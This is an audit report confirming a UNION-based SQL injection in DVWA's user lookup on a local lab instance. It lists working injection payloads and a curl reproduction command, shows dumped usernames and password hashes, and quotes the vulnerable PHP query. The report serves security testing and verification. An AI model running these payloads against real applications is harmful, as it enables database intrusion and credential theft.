# H1 Independent Audit — SQL Injection at `vulnerabilities/sqli/`

**Auditor role:** independent re-test (no verifier evidence consulted)  
**Hypothesis:** The user-ID lookup at `vulnerabilities/sqli/` builds SQL via string concatenation of the `id` parameter with no sanitization, enabling classic UNION-based SQL injection to extract user data.  
**Class:** `sqli`  
**Target:** `http://localhost:4280` (DVWA, security level **low**)  
**Date:** 2026-08-03  
**Verdict:** **audited-confirmed**

## Method (designed independently)

1. Authenticate as `admin` / `password` via `login.php` (CSRF `user_token` flow).
2. Confirm security cookie `security=low`.
3. Establish baseline on `GET /vulnerabilities/sqli/?id=1&Submit=Submit`.
4. Probes of my own design:
   - Boolean tautology: `id=1' AND 'AUDITX'='AUDITX`
   - Syntax break: `id=1'`
   - UNION with unique markers: `999' UNION SELECT 'AUDIT_MARKER_COL1_Z9Q7','AUDIT_MARKER_COL2_K4W2'-- -`
   - UNION data exfil with audit prefix: `999' UNION SELECT CONCAT('AUDITH1_',user),CONCAT('AUDITH1_',password) FROM users-- -`
5. Optional ground-truth source check of `targets/dvwa/vulnerabilities/sqli/source/low.php` (not verifier notes).

## Observations

### Baseline (`id=1`)

Response body includes:

```text
ID: 1
First name: admin
Surname: admin
```

### Boolean injection (marker `AUDITX`)

Request: `id=1' AND 'AUDITX'='AUDITX&Submit=Submit`

Response still returns the admin row, and echoes the injected predicate in the ID field — the single quote closed the intended string and the tautology was evaluated as SQL:

```text
ID: 1' AND 'AUDITX'='AUDITX
First name: admin
Surname: admin
```

### Syntax error disclosure

Request: `id=1'&Submit=Submit`

Server returns a raw MariaDB error (query construction is unsanitized and errors are reflected):

```text
You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near ''1''' at line 1
```

### UNION control (distinctive constants)

Payload:

```text
id=999' UNION SELECT 'AUDIT_MARKER_COL1_Z9Q7','AUDIT_MARKER_COL2_K4W2'-- -
```

Response rendered the attacker-chosen constants in the application’s first-name / surname slots:

```text
First name: AUDIT_MARKER_COL1_Z9Q7
Surname: AUDIT_MARKER_COL2_K4W2
```

These strings do not appear in any legitimate `users` row; their reflection proves the injected `SELECT` was executed and its columns bound into the page.

### UNION extraction of credentials

Payload:

```text
id=999' UNION SELECT CONCAT('AUDITH1_',user),CONCAT('AUDITH1_',password) FROM users-- -
```

Response returned multiple rows, including (marker-prefixed):

| user (First name field) | password hash (Surname field) |
|-------------------------|-------------------------------|
| `AUDITH1_admin` | `AUDITH1_5f4dcc3b5aa765d61d8327deb882cf99` |
| `AUDITH1_gordonb` | `AUDITH1_e99a18c428cb38d5f260853678922e03` |
| `AUDITH1_1337` | `AUDITH1_8d3533d75ae2c3966d7e0d4fcc69216b` |
| `AUDITH1_pablo` | `AUDITH1_0d107d09f5bbe40cade3de5c71e9e9b7` |
| `AUDITH1_smithy` | `AUDITH1_5f4dcc3b5aa765d61d8327deb882cf99` |

(MD5 `5f4dcc3b5aa765d61d8327deb882cf99` is the well-known hash of `password` — consistent with DVWA seed data, not required for the verdict.)

A second classic payload (`1' UNION SELECT user,password FROM users#`) likewise dumped usernames and password hashes into the same response fields.

## Source corroboration (independent)

`targets/dvwa/vulnerabilities/sqli/source/low.php` (security level low) assigns `$id = $_REQUEST['id']` and concatenates it directly:

```php
$query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
$result = mysqli_query($GLOBALS["___mysqli_ston"],  $query ) or die( '<pre>' . ... mysqli_error ... . '</pre>' );
```

No escaping, prepared statements, or type coercion on `id`. This matches live behavior.

## Success criterion

**Met.** Own payloads demonstrated (a) injectable string context, (b) error-based disclosure, and (c) UNION-based extraction of `users.user` / `users.password` into the page. Finding is real and independently reproducible.

## Reproduction commands (audit session)

```bash
# After login + security=low cookies in COOKIEJAR:
curl -s -b "$COOKIEJAR" --get "http://localhost:4280/vulnerabilities/sqli/" \
  --data-urlencode "id=999' UNION SELECT CONCAT('AUDITH1_',user),CONCAT('AUDITH1_',password) FROM users-- -" \
  --data-urlencode "Submit=Submit"
```
